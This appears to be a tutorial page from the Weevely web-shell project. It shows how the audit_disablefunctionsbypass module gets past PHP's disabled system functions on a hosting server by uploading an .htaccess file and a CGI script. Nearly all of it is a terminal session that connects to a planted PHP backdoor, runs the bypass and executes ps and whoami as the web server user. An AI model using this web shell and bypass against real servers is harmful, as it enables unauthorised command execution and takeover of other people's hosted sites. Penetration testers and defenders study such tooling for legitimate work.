The following technique has been presented in ASDIZZLE's blog article [Getting shell access with PHP system functions disabled](https://blog.asdizzle.com/index.php/2016/05/02/getting-shell-access-with-php-system-functions-disabled/).

This tutorial shows how to gain shell command execution on hosting servers which does not allow any system-like function.

## Configuration

* **Example PHP configuration**: `disable_functions = system, proc_open, popen, passthru, shell_exec, exec, python_eval, perl_system`
* **Used modules**: `audit_disablefunctionsbypass`

## Session

The module will automatically perform the checks, upload the `.htaccess` and CGI script and run a pseudo system shell on the remote server.

```
$ ./weevely.py http://localhost/asd.php asdasd

[+] weevely 3.2.0

[+] Target:	www-data@target:/var/www/html
[+] Session:	_/weevely/sessions/localhost/asd_0.session
[+] Shell:	PHP interpreter

[+] Browse the filesystem or execute commands starts the connection
[+] to the target. Type :help for more information.

weevely> 
www-data@target:/var/www/html PHP> :audit_disablefunctionbypass
[-][disablefunctionbypass] After usage, use ':file_rm' to remove '/var/www/html/.htaccess' and '/var/www/html/acubu.ved'
[-][disablefunctionbypass] Run console without reinstalling with ':audit_disablefunctionbypass -just-run http://localhost/acubu.ved'
[-][disablefunctionbypass] Type 'quit' to return to weevely shell. Requests are not obfuscated
CGI shell replacement $ ps -aux
  PID TTY          TIME CMD
24693 ?        00:00:00 apache2
24694 ?        00:00:00 apache2
24695 ?        00:00:00 apache2
24696 ?        00:00:00 apache2
24697 ?        00:00:00 apache2
24859 ?        00:00:00 acubu.ved
24864 ?        00:00:00 ps

CGI shell replacement $ quit
www-data@emilio-lin:/var/www/html PHP> 
```

To avoid running every time the installing process, you can run directly the shell replacement console pointing to the right URL with the `-just-run` option.

```
www-data@emilio-lin:/var/www/html PHP> :audit_disablefunctionbypass -just-run http://localhost/acubu.ved
[-][disablefunctionbypass] Type 'quit' to return to weevely shell. Requests are not obfuscated
CGI shell replacement $ whoami
www-data

CGI shell replacement $ 

```